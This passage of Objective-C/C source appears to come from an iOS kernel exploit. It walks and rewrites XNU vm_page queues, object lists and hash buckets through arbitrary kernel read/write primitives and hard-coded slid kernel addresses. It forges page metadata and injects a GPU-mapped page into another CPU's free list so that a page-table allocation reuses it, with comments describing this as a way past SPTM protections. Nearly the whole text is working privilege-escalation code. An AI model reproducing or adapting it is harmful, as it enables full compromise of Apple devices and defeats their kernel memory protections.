        if (!KReadU64(prevVA, &pq) || (uint32_t)(pq & 0xffffffffULL) != pP) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT FREEINJ_UNLINK_REJECT reason=queue_prev_back prev=0x%llx pq=0x%llx p=0x%x",
                prevVA, pq, pP]);
            goto fail_busy;
        }
    }
    if (!UPTLivePlan32(nextVA + 4ULL, prevP) ||
        !UPTLivePlan32(prevVA, nextP)) {
        BypassLog(@"BYPASS UPT FREEINJ_UNLINK_REJECT reason=queue_zero_qword");
        goto fail_busy;
    }

    // ---- VM object memq (q2 = vmp_listq next/prev, object memq at +0) ----
    uint32_t objP = UPTQueuePack(objVA);
    if ((uint64_t)UPTQueueUnpack(objP) != objVA) goto fail_busy;
    uint64_t objQ2 = 0;
    if (!KReadU64(objVA, &objQ2)) goto fail_busy;
    uint32_t onP = (uint32_t)(live[2] & 0xffffffffULL);
    uint32_t opP = (uint32_t)(live[2] >> 32);
    if (!UPTPageQueuePtrValid(onP, objVA) ||
        !UPTPageQueuePtrValid(opP, objVA)) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_UNLINK_REJECT reason=obj_links meta=0x%llx obj=0x%llx on=0x%x op=0x%x",
            metaVA, objVA, onP, opP]);
        goto fail_busy;
    }
    uint64_t onVA = UPTQueueUnpack(onP);
    uint64_t opVA = UPTQueueUnpack(opP);
    if (onVA == metaVA || opVA == metaVA) {
        BypassLog(@"BYPASS UPT FREEINJ_UNLINK_REJECT reason=obj_self");
        goto fail_busy;
    }
    if (onVA == objVA) {
        if ((uint32_t)(objQ2 >> 32) != pP) goto fail_busy;
    } else {
        uint64_t q2n = 0;
        if (!KReadU64(onVA + 0x10ULL, &q2n) ||
            (uint32_t)(q2n >> 32) != pP) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT FREEINJ_UNLINK_REJECT reason=obj_next_back next=0x%llx q2=0x%llx p=0x%x",
                onVA, q2n, pP]);
            goto fail_busy;
        }
    }
    if (opVA == objVA) {
        if ((uint32_t)(objQ2 & 0xffffffffULL) != pP) goto fail_busy;
    } else {
        uint64_t q2p = 0;
        if (!KReadU64(opVA + 0x10ULL, &q2p) ||
            (uint32_t)(q2p & 0xffffffffULL) != pP) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT FREEINJ_UNLINK_REJECT reason=obj_prev_back prev=0x%llx q2=0x%llx p=0x%x",
                opVA, q2p, pP]);
            goto fail_busy;
        }
    }
    uint64_t objCountQ = 0;
    if (!KReadU64(objVA + 0x28ULL, &objCountQ)) goto fail_busy;
    uint32_t refCount = (uint32_t)(objCountQ & 0xffffffffULL);
    uint32_t resident = (uint32_t)(objCountQ >> 32);
    if (resident == 0) goto fail_busy;
    uint64_t newCountQ = (uint64_t)refCount |
        ((uint64_t)(resident - 1U) << 32);
    if (newCountQ == 0) {
        BypassLog(@"BYPASS UPT FREEINJ_UNLINK_REJECT reason=count_zero");
        goto fail_busy;
    }
    uint64_t hint = 0;
    if (!KReadU64(objVA + 0x20ULL, &hint)) goto fail_busy;
    uint64_t newHint = hint;
    BOOL hintChanged = NO;
    if (hint == metaVA) {
        if (onVA != objVA) newHint = onVA;
        else if (opVA != objVA) newHint = opVA;
        else newHint = 0;
        if (newHint == 0) {
            BypassLog(@"BYPASS UPT FREEINJ_UNLINK_REJECT reason=hint_null");
            goto fail_busy;
        }
        hintChanged = YES;
    }
    if (hintChanged && (newHint & 7ULL)) {
        BypassLog(@"BYPASS UPT FREEINJ_UNLINK_REJECT reason=hint_unaligned");
        goto fail_busy;
    }

    // ---- Object/offset hash bucket (vmp_object/vmp_offset -> bucket) ----
    uint32_t hashMask = 0, bucketHash = 0, bucketCount = 0;
    uint64_t bucketsPtr = 0;
    if (!KReadBytes(0xfffffff007de145cULL + gSlide, &hashMask, 4) ||
        !KReadBytes(0xfffffff007de1464ULL + gSlide, &bucketHash, 4) ||
        !KReadBytes(0xfffffff007de1480ULL + gSlide, &bucketCount, 4) ||
        !KReadU64(0xfffffff007de1488ULL + gSlide, &bucketsPtr) ||
        !UPTIsKernelVA(bucketsPtr) || hashMask == 0 ||
        (hashMask & (hashMask + 1U)) != 0 || bucketCount == 0) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_UNLINK_REJECT reason=hash_globals mask=0x%x bh=0x%x count=%u buckets=0x%llx slide=0x%llx",
            hashMask, bucketHash, bucketCount, bucketsPtr, gSlide]);
        goto fail_busy;
    }
    uint32_t offTop = (uint32_t)(live[4] >> 14);
    uint32_t hashId = ((uint32_t)objVA * bucketHash +
        (offTop ^ bucketHash)) & hashMask;
    uint64_t bucketAddr = 0;
    const char *bucketKind = "normal";
    if (hashId < bucketCount) {
        bucketAddr = bucketsPtr + (uint64_t)hashId * 4ULL;
    } else {
        // 24A446 vm_page_insert_internal routes hash ids >= bucket_count
        // to an overflow bucket table: entry = base + (id-count)*0x40,
        // with the packed bucket head at entry+0x3c.
        uint64_t overflowBase = 0;
        if (!KReadU64(0xfffffff007e08010ULL + gSlide, &overflowBase) ||
            !UPTIsKernelVA(overflowBase)) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT FREEINJ_UNLINK_REJECT reason=hash_overflow_globals id=0x%x count=%u base=0x%llx",
                hashId, bucketCount, overflowBase]);
            goto fail_busy;
        }
        uint64_t idx = (uint64_t)(hashId - bucketCount);
        bucketAddr = overflowBase + idx * 0x40ULL + 0x3cULL;
        bucketKind = "overflow";
    }
    if (!UPTIsKernelVA(bucketAddr) || !UPTIsKernelVA(bucketAddr + 3ULL)) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_UNLINK_REJECT reason=hash_bucket id=0x%x mask=0x%x count=%u kind=%s addr=0x%llx",
            hashId, hashMask, bucketCount, bucketKind, bucketAddr]);
        goto fail_busy;
    }
    uint32_t bucketHeadP = 0;
    if (!KReadBytes(bucketAddr, &bucketHeadP, 4)) goto fail_busy;
    uint32_t targetNextP = (uint32_t)(live[3] & 0xffffffffULL);
    uint32_t curP = bucketHeadP;
    uint64_t prevField = 0;
    BOOL foundInHash = NO;
    for (int steps = 0; curP != 0 && steps < 2048; ++steps) {
        uint64_t curVA = UPTQueueUnpack(curP);
        if (!UPTMetaPtrOk(curVA)) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT FREEINJ_UNLINK_REJECT reason=hash_chain cur=0x%llx",
                curVA]);
            goto fail_busy;
        }
        uint64_t q3 = 0, q4 = 0;
        if (!KReadU64(curVA + 0x18ULL, &q3) ||
            !KReadU64(curVA + 0x20ULL, &q4)) goto fail_busy;
        if (curVA == metaVA) {
            if ((uint32_t)(q3 >> 32) != objPacked || q4 != live[4]) {
                BypassLog([NSString stringWithFormat:
                    @"BYPASS UPT FREEINJ_UNLINK_REJECT reason=hash_key q3=0x%llx q4=0x%llx wantObj=0x%x wantOff=0x%llx",
                    q3, q4, objPacked, live[4]]);
                goto fail_busy;
            }
            foundInHash = YES;
            break;
        }
        prevField = curVA + 0x18ULL;
        curP = (uint32_t)(q3 & 0xffffffffULL);
    }
    if (!foundInHash) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_UNLINK_REJECT reason=hash_not_found id=0x%x head=0x%x kind=%s count=%u meta=0x%llx",
            hashId, bucketHeadP, bucketKind, bucketCount, metaVA]);
        goto fail_busy;
    }
    if (prevField == 0) {
        if (!UPTLivePlan32(bucketAddr, targetNextP)) {
            BypassLog(@"BYPASS UPT FREEINJ_UNLINK_REJECT reason=hash_zero_qword");
            goto fail_busy;
        }
    } else {
        uint64_t prevQ = 0;
        if (!KReadU64(prevField, &prevQ)) goto fail_busy;
        uint64_t wantQ = (prevQ & 0xffffffff00000000ULL) |
            (uint64_t)targetNextP;
        if (wantQ == 0) {
            BypassLog(@"BYPASS UPT FREEINJ_UNLINK_REJECT reason=hash_prev_zero");
            goto fail_busy;
        }
    }

    // ---- Perform the validated unlink ----
    BOOL ok = YES;
    ok = UPTLiveWrite32(nextVA + 4ULL, prevP) && ok;
    ok = UPTLiveWrite32(prevVA, nextP) && ok;
    if (onVA == objVA) {
        ok = UPTLiveWrite32(objVA + 4ULL, opP) && ok;
    } else {
        ok = UPTLiveWrite32(onVA + 0x14ULL, opP) && ok;
    }
    if (opVA == objVA) {
        ok = UPTLiveWrite32(objVA, onP) && ok;
    } else {
        ok = UPTLiveWrite32(opVA + 0x10ULL, onP) && ok;
    }
    if (hintChanged) {
        ok = UPTLiveWriteQword(objVA + 0x20ULL, newHint) && ok;
    }
    ok = UPTLiveWriteQword(objVA + 0x28ULL, newCountQ) && ok;
    if (prevField == 0) {
        ok = UPTLiveWrite32(bucketAddr, targetNextP) && ok;
    } else {
        uint64_t prevQ = 0;
        uint64_t wantQ = 0;
        if (KReadU64(prevField, &prevQ)) {
            wantQ = (prevQ & 0xffffffff00000000ULL) |
                (uint64_t)targetNextP;
            ok = UPTLiveWriteQword(prevField, wantQ) && ok;
        } else {
            ok = NO;
        }
    }
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT FREEINJ_UNLINK ok=%d meta=0x%llx qs=%u head=0x%llx obj=0x%llx objP=0x%x off=0x%llx q0n=0x%x q0p=0x%x q2n=0x%x q2p=0x%x hintWas=%d hint=0x%llx resident=%u->%u hashId=0x%x bucket=0x%llx prevField=0x%llx nextM=0x%x busy=0x%llx",
        ok ? 1 : 0, metaVA, qs, headVA, objVA, objPacked, live[4],
        nextP, prevP, onP, opP, hintChanged ? 1 : 0, newHint,
        resident, resident - 1U, hashId, bucketAddr, prevField,
        targetNextP, busyQ5]);
    return ok;

fail_busy:
    if (busyChanged) {
        BOOL restored = UPTLiveWriteQword(metaVA + 0x28ULL, oldQ5);
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_UNLINK_FAIL meta=0x%llx busyRestored=%d",
            metaVA, restored ? 1 : 0]);
    }
    return NO;
}

// A helper thread parked in userspace on a different CPU from the injecting
// thread.  It never enters the kernel while spinning; once the injecting
// thread publishes the target page to that CPU's free-list head it faults
// block 1 immediately, so the leaf page-table allocation is the very next
// allocation on the poisoned CPU.
typedef struct {
    volatile int ready;
    volatile int go;
    volatile int stop;
    volatile int setupOk;
    volatile int faultDone;
    volatile int armRT;
    volatile int rtReady;
    volatile int rtArmed;
    volatile int rtKr;
    volatile int rtRevertKr;
    volatile int scrub;
    volatile int scrubDone;
    volatile int scrubOk;
    volatile uint64_t rtComp;
    volatile uint64_t thread;
    volatile uint64_t faultVA;
    volatile uint8_t *scrubBase;
    volatile uint64_t scrubSize;
} UPTFaultWorkerState;

static UPTFaultWorkerState gUPTFaultWorker;

static int UPTApplyRealtime(uint64_t *outComp) {
    static const uint32_t kCand[] = {
        100000000u, 50000000u, 20000000u, 10000000u, 5000000u,
        2000000u, 1000000u, 500000u, 200000u, 100000u,
        50000u, 20000u, 10000u
    };
    mach_port_t port = mach_thread_self();
    int last = KERN_FAILURE;
    for (size_t i = 0; i < sizeof(kCand) / sizeof(kCand[0]); ++i) {
        thread_time_constraint_policy_data_t tcp;
        memset(&tcp, 0, sizeof(tcp));
        tcp.period = 0;
        tcp.computation = kCand[i];
        tcp.constraint = kCand[i];
        tcp.preemptible = 0;
        last = (int)thread_policy_set(port, THREAD_TIME_CONSTRAINT_POLICY,
            (thread_policy_t)&tcp, THREAD_TIME_CONSTRAINT_POLICY_COUNT);
        if (last == KERN_SUCCESS) {
            if (outComp) *outComp = (uint64_t)kCand[i];
            break;
        }
    }
    if (port != MACH_PORT_NULL) {
        mach_port_deallocate(mach_task_self(), port);
    }
    return last;
}

static int UPTRestoreTimeshare(void) {
    mach_port_t port = mach_thread_self();
    thread_extended_policy_data_t ext;
    memset(&ext, 0, sizeof(ext));
    ext.timeshare = TRUE;
    int kr = (int)thread_policy_set(port, THREAD_EXTENDED_POLICY,
        (thread_policy_t)&ext, THREAD_EXTENDED_POLICY_COUNT);
    if (port != MACH_PORT_NULL) {
        mach_port_deallocate(mach_task_self(), port);
    }
    return kr;
}

static void *UPTFaultWorkerSpin(UPTFaultWorkerState *st) {
    volatile uint8_t stackTouch[8192];
    for (size_t i = 0; i < sizeof(stackTouch); ++i) {
        stackTouch[i] = (uint8_t)(i * 131u);
    }
    __atomic_store_n(&st->ready, 1, __ATOMIC_RELEASE);
    int rtApplied = 0;
    int scrubDone = 0;
    while (!__atomic_load_n(&st->stop, __ATOMIC_ACQUIRE)) {
        if (!rtApplied &&
            __atomic_load_n(&st->armRT, __ATOMIC_ACQUIRE)) {
            uint64_t comp = 0;
            int kr = UPTApplyRealtime(&comp);
            st->rtKr = kr;
            st->rtComp = comp;
            if (kr == KERN_SUCCESS) {
                /* Force a fresh RT dispatch/quantum before reporting ready. */
                sched_yield();
            }
            rtApplied = 1;
            __atomic_store_n(&st->rtArmed, 1, __ATOMIC_RELEASE);
            __atomic_store_n(&st->rtReady, 1, __ATOMIC_RELEASE);
        }
        if (!scrubDone &&
            __atomic_load_n(&st->scrub, __ATOMIC_ACQUIRE)) {
            // The publication and synthetic vm_page metadata are written by
            // the ANE carrier, not by this CPU.  Evict every L1/L2 line this
            // CPU may still hold from before those writes (including any
            // dirty write-back of the per-CPU free_pages head or the target
            // page's metadata).  After this point the worker must not enter
            // the kernel until the final fault, otherwise a kernel entry
            // could reload a stale line between publication and the fault.
            volatile uint8_t *p = st->scrubBase;
            uint64_t n = st->scrubSize;
            if (p && n >= 1024) {
                uint8_t v = 0x5a;
                for (uint64_t i = 0; i < n; i += 64ULL) {
                    p[i] = (uint8_t)(v + (uint8_t)(i >> 6));
                }
                for (uint64_t i = n - 64ULL; i > 0; i -= 64ULL) {
                    p[i] = (uint8_t)(p[i] ^ 0x01U);
                }
            }
            __atomic_store_n(&st->scrubDone, 1, __ATOMIC_RELEASE);
            scrubDone = 1;
        }
        if (__atomic_load_n(&st->go, __ATOMIC_ACQUIRE)) {
            *(volatile uint64_t *)(uintptr_t)st->faultVA =
                0x5350524159504148ULL;
            __atomic_store_n(&st->faultDone, 1, __ATOMIC_RELEASE);
            break;
        }
        __asm__ __volatile__("yield" ::: "memory");
    }
    if (rtApplied) {
        st->rtRevertKr = UPTRestoreTimeshare();
    }
    return NULL;
}

static void *UPTFaultWorkerEntry(void *arg) {
    UPTFaultWorkerState *st = (UPTFaultWorkerState *)arg;
    pthread_set_qos_class_self_np(QOS_CLASS_USER_INTERACTIVE, 0);
    uint64_t th = 0, pk = 0, cp = 0;
    if (!UPTFindCurrentThread(&th, &pk, &cp) || !th) {
        __atomic_store_n(&st->setupOk, 0, __ATOMIC_RELEASE);
        __atomic_store_n(&st->ready, 1, __ATOMIC_RELEASE);
        while (!__atomic_load_n(&st->stop, __ATOMIC_ACQUIRE)) {
            __asm__ __volatile__("yield" ::: "memory");
        }
        return NULL;
    }
    st->thread = th;
    // Populate this CPU's zero-page cache slot before parking in userspace.
    // Zero-fill allocations on this CPU then keep using slot0 instead of
    // stealing the injected list head.
    size_t pg = (size_t)vm_page_size;
    void *warm = mmap(NULL, pg * 8, PROT_READ | PROT_WRITE,
                      MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (warm != MAP_FAILED) {
        volatile uint8_t *p = (volatile uint8_t *)warm;
        for (size_t i = 0; i < 8; ++i) p[i * pg] = (uint8_t)(0x40 + i);
    }
    // Preallocate and pre-fault a buffer large enough to evict this core's
    // entire L1/L2 (and some LLC) at the publication point.  It is mapped
    // before applying the real-time policy so the scrub itself never faults
    // a page or enters the kernel.
    const uint64_t scrubBytes = 64ULL * 1024ULL * 1024ULL;
    void *scrub = mmap(NULL, (size_t)scrubBytes,
                       PROT_READ | PROT_WRITE,
                       MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (scrub != MAP_FAILED) {
        volatile uint8_t *p = (volatile uint8_t *)scrub;
        for (uint64_t off = 0; off < scrubBytes; off += (uint64_t)pg) {
            p[off] = (uint8_t)(off >> 12);
        }
        p[scrubBytes - 1] = 0x5a;
        st->scrubBase = p;
        st->scrubSize = scrubBytes;
        __atomic_store_n(&st->scrubOk, 1, __ATOMIC_RELEASE);
    }
    __atomic_store_n(&st->setupOk, 1, __ATOMIC_RELEASE);
    return UPTFaultWorkerSpin(st);
}

static BOOL UPTReadThreadPC(uint64_t thread, uint64_t *outPacked,
                            uint64_t *outCpud, uint64_t *outX9) {
    if (outPacked) *outPacked = 0;
    if (outCpud) *outCpud = 0;
    if (outX9) *outX9 = 0;
    if (!thread) return NO;
    uint64_t pc[2] = {0, 0};
    if (!KReadBytes(thread + 0x1b0ULL, pc, 16)) return NO;
    uint64_t packed = pc[0], cpud = pc[1];
    if (packed == 0 || cpud == 0) return NO;
    int64_t perBase = (int64_t)packed >> 16;
    uint64_t x9 = 0xfffffff00b7302a0ULL + gSlide + (uint64_t)perBase;
    if (!UPTIsKernelVA(x9) || cpud != x9 + 0x6470ULL) return NO;
    if (outPacked) *outPacked = packed;
    if (outCpud) *outCpud = cpud;
    if (outX9) *outX9 = x9;
    return YES;
}

// Make one live GPU-mapped page look like a clean canonical free page and
// publish it as another CPU's per-CPU free-list head while a helper thread
// parks on that CPU.  The helper faults block 1 immediately after the quiet
// publish, so the leaf page-table allocation is the first allocation on the
// poisoned CPU.  The injecting CPU never touches the poisoned head.
static BOOL UPTInjectFreePageCPU(UPTEnv *env, int b, int k,
                                 uint64_t faultVA,
                                 uint64_t *outMetaVA,
                                 uint64_t *outFreeHeadAddr) {
    if (outMetaVA) *outMetaVA = 0;
    if (outFreeHeadAddr) *outFreeHeadAddr = 0;
    if (!env || !gVM.valid || b < 0 || b >= env->nbuf ||
        k < 0 || k >= UPT_NPAGES || !faultVA) return NO;
    UPTBuf *bb = &env->bufs[b];
    if (!bb->havePT[k] || !bb->managed[k]) return NO;
    uint64_t pa = bb->pa[k];
    uint32_t pnum = (uint32_t)(pa >> 14);
    if (pnum < gVM.firstPnum ||
        (uint64_t)(pnum - gVM.firstPnum) >= (uint64_t)gVM.count) return NO;
    uint64_t metaVA = gVM.pagesPtr +
        (uint64_t)(pnum - gVM.firstPnum) * 0x40ULL;
    if (!UPTMetaPtrOk(metaVA)) return NO;

    uint64_t mainThread = 0, packedScan = 0, cpudScan = 0;
    if (!UPTFindCurrentThread(&mainThread, &packedScan, &cpudScan) ||
        !mainThread) return NO;

    // Wait for the target-only GPU shader to wire the target page before
    // taking the metadata snapshot.  All polling happens before the page is
    // published and before any metadata is modified.
    uint64_t before[8] = {0};
    uint16_t wire = 0;
    uint8_t qs = 0;
    BOOL wired = NO;
    for (int tries = 0; tries < 500; ++tries) {
        if (!KReadBytes(metaVA, before, sizeof(before))) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT FREEINJ_META_READ_FAIL meta=0x%llx", metaVA]);
            return NO;
        }
        wire = 0;
        memcpy(&wire, ((const uint8_t *)before) + 0x28, 2);
        qs = (uint8_t)((before[5] >> 16) & 0x0fULL);
        if (wire > 0 && (qs == 14 || qs == 1)) {
            wired = YES;
            break;
        }
        usleep(1000);
    }
    BOOL canonical = (before[5] & 0x00800000ULL) != 0;
    if (!wired || !canonical || before[0] != 0 || before[1] != 0) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_REJECT reason=target_state wired=%d qs=%u wire=%u canon=%d q0=0x%llx q1=0x%llx",
            wired ? 1 : 0, qs, wire, canonical ? 1 : 0, before[0],
            before[1]]);
        return NO;
    }

    uint64_t desired[8];
    memcpy(desired, before, sizeof(desired));
    desired[0] = 0;
    desired[3] = 0;
    desired[4] = 0;
    // Clean canonical free-page template: wire=0, q_state=0, canonical=1,
    // flags byte=0, flags4=0 (not tabled/hashed/pmapped).  q2 (old object
    // memq links) is preserved until pmap_enqueue_pages re-links the page.
    desired[5] = 0x0000000000800000ULL;

    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT FREEINJ_PRE pa=0x%llx meta=0x%llx mainThread=0x%llx scanPacked=0x%llx scanCpud=0x%llx q0=0x%llx q1=0x%llx q2=0x%llx q3=0x%llx q4=0x%llx q5=0x%llx wire=%u qs=%u canon=%d desired3=0x%llx desired4=0x%llx desired5=0x%llx",
        pa, metaVA, mainThread, packedScan, cpudScan, before[0], before[1],
        before[2], before[3], before[4], before[5], wire, qs,
        canonical ? 1 : 0, desired[3], desired[4], desired[5]]);

    // Drop the target page's CPU mapping (and SPTM frame reference) while
    // the MTLBuffer still keeps the physical page resident, wired, and
    // GPU-mapped.  The subsequent leaf-table allocation must retype a page
    // with no SPTM CPU references; only the stale GPU/GMMU mapping remains.
    uint64_t targetVA = (uint64_t)(bb->base +
        (size_t)k * (size_t)env->pageSize);
    BypassPteWalk upre = WalkUserVA(targetVA);
    if (!upre.ok || upre.pa != pa) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_REJECT reason=stale_target_va va=0x%llx pa=0x%llx walkOk=%d walkPA=0x%llx",
            targetVA, pa, upre.ok ? 1 : 0, upre.ok ? upre.pa : 0]);
        return NO;
    }
    uint64_t preCanary = 0;
    if (!KReadU64(upre.alias, &preCanary) || preCanary != bb->canary[k]) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_REJECT reason=canary_changed va=0x%llx pa=0x%llx canary=0x%llx expect=0x%llx",
            targetVA, pa, preCanary, bb->canary[k]]);
        return NO;
    }
    errno = 0;
    int urc = munmap((void *)(uintptr_t)targetVA, env->pageSize);
    int uerr = errno;
    BypassPteWalk upost = WalkUserVA(targetVA);
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT FREEINJ_UNMAP va=0x%llx rc=%d errno=%d preOk=%d preLeaf=0x%llx prePA=0x%llx postOk=%d postPA=0x%llx",
        targetVA, urc, uerr, upre.ok ? 1 : 0, upre.ok ? upre.leaf : 0,
        upre.ok ? upre.pa : 0, upost.ok ? 1 : 0, upost.ok ? upost.pa : 0]);
    if (urc != 0 || (upost.ok && upost.pa == pa)) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_REJECT reason=cpu_unmap_failed va=0x%llx rc=%d errno=%d",
            targetVA, urc, uerr]);
        return NO;
    }

    // Start the helper thread that will park on another CPU.
    UPTFaultWorkerState *ws = &gUPTFaultWorker;
    ws->ready = 0; ws->go = 0; ws->stop = 0; ws->setupOk = 0;
    ws->faultDone = 0; ws->armRT = 0; ws->rtReady = 0;
    ws->rtArmed = 0; ws->rtKr = 0; ws->rtRevertKr = 0;
    ws->scrub = 0; ws->scrubDone = 0; ws->scrubOk = 0;
    ws->scrubBase = NULL; ws->scrubSize = 0;
    ws->rtComp = 0; ws->thread = 0; ws->faultVA = faultVA;
    __sync_synchronize();
    pthread_t wthread;
    gUPTInjWarmStartNs = NowNs();
    int perr = pthread_create(&wthread, NULL, UPTFaultWorkerEntry, ws);
    if (perr != 0) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_REJECT reason=worker_spawn err=%d", perr]);
        return NO;
    }
    uint64_t spawnStart = NowNs();
    while (!__atomic_load_n(&ws->ready, __ATOMIC_ACQUIRE) &&
           (NowNs() - spawnStart) < 5000000000ULL) {
        usleep(1000);
    }
    if (!__atomic_load_n(&ws->ready, __ATOMIC_ACQUIRE) ||
        !__atomic_load_n(&ws->setupOk, __ATOMIC_ACQUIRE) ||
        !ws->thread) {
        __atomic_store_n(&ws->stop, 1, __ATOMIC_RELEASE);
        pthread_join(wthread, NULL);
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_REJECT reason=worker_setup ready=%d ok=%d thread=0x%llx",
            (int)ws->ready, (int)ws->setupOk,
            (unsigned long long)ws->thread]);
        return NO;
    }

    // Ensure the injecting thread and the parked helper are on different
    // CPUs.  If they collide, block briefly so the scheduler moves the
    // injecting thread; the helper stays parked on its CPU.
    uint64_t mainPacked = 0, mainCpud = 0, mainX9 = 0;
    uint64_t wPacked = 0, wCpud = 0, x9W = 0;
    BOOL distinct = NO;
    uint32_t cpuMain = 0, cpuWorker = 0;
    for (int attempt = 0; attempt < 12; ++attempt) {
        if (!UPTReadThreadPC(mainThread, &mainPacked, &mainCpud, &mainX9) ||
            !UPTReadThreadPC((uint64_t)ws->thread, &wPacked, &wCpud, &x9W)) {
            break;
        }
        cpuMain = (uint32_t)(mainPacked & 0xffffULL);
        cpuWorker = (uint32_t)(wPacked & 0xffffULL);
        if (cpuMain != cpuWorker) {
            distinct = YES;
            break;
        }
        usleep(2000);
    }
    if (!distinct) {
        __atomic_store_n(&ws->stop, 1, __ATOMIC_RELEASE);
        pthread_join(wthread, NULL);
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_REJECT reason=same_cpu mainCpu=%u workerCpu=%u",
            cpuMain, cpuWorker]);
        return NO;
    }
    gUPTInjWarmDoneNs = NowNs();

    // Read the parked CPU's free-page magazine, verify slot0 is populated
    // and that an atomic max will publish the target (metaVA > current head).
    uint64_t fq[2] = {0, 0};
    if (!KReadBytes(x9W, fq, 16)) {
        __atomic_store_n(&ws->stop, 1, __ATOMIC_RELEASE);
        pthread_join(wthread, NULL);
        BypassLog(@"BYPASS UPT FREEINJ_REJECT reason=per_cpu_read_fail");
        return NO;
    }
    uint64_t slot0B = fq[0], headB = fq[1];
    gUPTInjBSlot0Before = slot0B;
    gUPTInjBHeadBefore = headB;
    gUPTInjBX9 = x9W;
    gUPTInjBWorkerCpu = cpuWorker;
    gUPTInjBMainCpu = cpuMain;
    if (slot0B == 0 || (headB != 0 &&
        (headB >= metaVA || !UPTMetaPtrOk(headB)))) {
        __atomic_store_n(&ws->stop, 1, __ATOMIC_RELEASE);
        pthread_join(wthread, NULL);
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_REJECT reason=per_cpu_state slot0=0x%llx head=0x%llx meta=0x%llx workerCpu=%u",
            slot0B, headB, metaVA, cpuWorker]);
        return NO;
    }
    if (headB) {
        uint64_t hm[8] = {0};
        if (KReadBytes(headB, hm, sizeof(hm))) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT FREEINJ_HEADB meta=0x%llx q0=0x%llx q1=0x%llx q2=0x%llx q3=0x%llx q4=0x%llx q5=0x%llx",
                headB, hm[0], hm[1], hm[2], hm[3], hm[4], hm[5]]);
        }
    }

    // Final target snapshot immediately before modifying metadata.
    if (!KReadBytes(metaVA, before, sizeof(before))) {
        __atomic_store_n(&ws->stop, 1, __ATOMIC_RELEASE);
        pthread_join(wthread, NULL);
        BypassLog(@"BYPASS UPT FREEINJ_REJECT reason=final_meta_read_fail");
        return NO;
    }
    wire = 0;
    memcpy(&wire, ((const uint8_t *)before) + 0x28, 2);
    qs = (uint8_t)((before[5] >> 16) & 0x0fULL);
    canonical = (before[5] & 0x00800000ULL) != 0;
    if (!(wire > 0 && (qs == 14 || qs == 1)) || !canonical ||
        before[0] != 0 || before[1] != 0) {
        __atomic_store_n(&ws->stop, 1, __ATOMIC_RELEASE);
        pthread_join(wthread, NULL);
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_REJECT reason=final_target_state wired=%d qs=%u wire=%u canon=%d",
            (wire > 0 && (qs == 14 || qs == 1)) ? 1 : 0, qs, wire,
            canonical ? 1 : 0]);
        return NO;
    }
    memcpy(desired, before, sizeof(desired));
    desired[0] = 0;
    desired[3] = 0;
    desired[4] = 0;
    desired[5] = 0x0000000000800000ULL;

    // Critical section: synthesize the target's vm_page metadata while it is
    // still private (not yet on a free-list head).  The final CPU and
    // magazine validation happens after these slow writes, immediately
    // before publication, so the helper's CPU is fresh.
    gUPTInjPrepStartNs = NowNs();
    gUPTInjCritStartNs = gUPTInjPrepStartNs;
    BOOL mok = YES;
    for (int qi = 0; qi < 6 && mok; ++qi) {
        if (before[qi] == desired[qi]) continue;
        if (krw_kwrite64_synth_quiet(metaVA + (uint64_t)qi * 8ULL,
                                     desired[qi]) != KRWStatusOK) {
            mok = NO;
        }
    }
    gUPTInjReadDoneNs = NowNs();
    if (!mok) {
        __atomic_store_n(&ws->stop, 1, __ATOMIC_RELEASE);
        pthread_join(wthread, NULL);
        BOOL restored = UPTRestoreSyntheticMeta(metaVA, before, desired);
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_META_WRITE_FAIL meta=0x%llx restored=%d",
            metaVA, restored ? 1 : 0]);
        return NO;
    }

    // Final validation immediately before publication.  Re-read the helper's
    // CPU and the parked CPU's free-page magazine after the slow metadata
    // writes.  The very last read is the helper's CPU so the publish carrier
    // and wake happen while it is still parked on that CPU.
    BOOL finalOk = NO;
    uint64_t freeHeadAddr = 0;
    for (int attempt = 0; attempt < 8; ++attempt) {
        if (!UPTReadThreadPC((uint64_t)ws->thread, &wPacked, &wCpud, &x9W)) {
            break;
        }
        cpuWorker = (uint32_t)(wPacked & 0xffffULL);
        uint64_t fq2[2] = {0, 0};
        if (!KReadBytes(x9W, fq2, 16)) break;
        slot0B = fq2[0];
        headB = fq2[1];
        if (slot0B == 0 || (headB != 0 &&
            (headB >= metaVA || !UPTMetaPtrOk(headB)))) {
            usleep(1000);
            continue;
        }
        if (!UPTReadThreadPC(mainThread, &mainPacked, &mainCpud, &mainX9)) {
            break;
        }
        cpuMain = (uint32_t)(mainPacked & 0xffffULL);
        if (cpuMain == cpuWorker) {
            usleep(1000);
            continue;
        }
        uint64_t wPacked2 = 0, wCpud2 = 0, x9W2 = 0;
        if (!UPTReadThreadPC((uint64_t)ws->thread, &wPacked2, &wCpud2,
                             &x9W2)) {
            break;
        }
        uint32_t cpuWorker2 = (uint32_t)(wPacked2 & 0xffffULL);
        if (x9W2 != x9W || cpuWorker2 != cpuWorker ||
            cpuWorker2 == cpuMain) {
            usleep(1000);
            continue;
        }
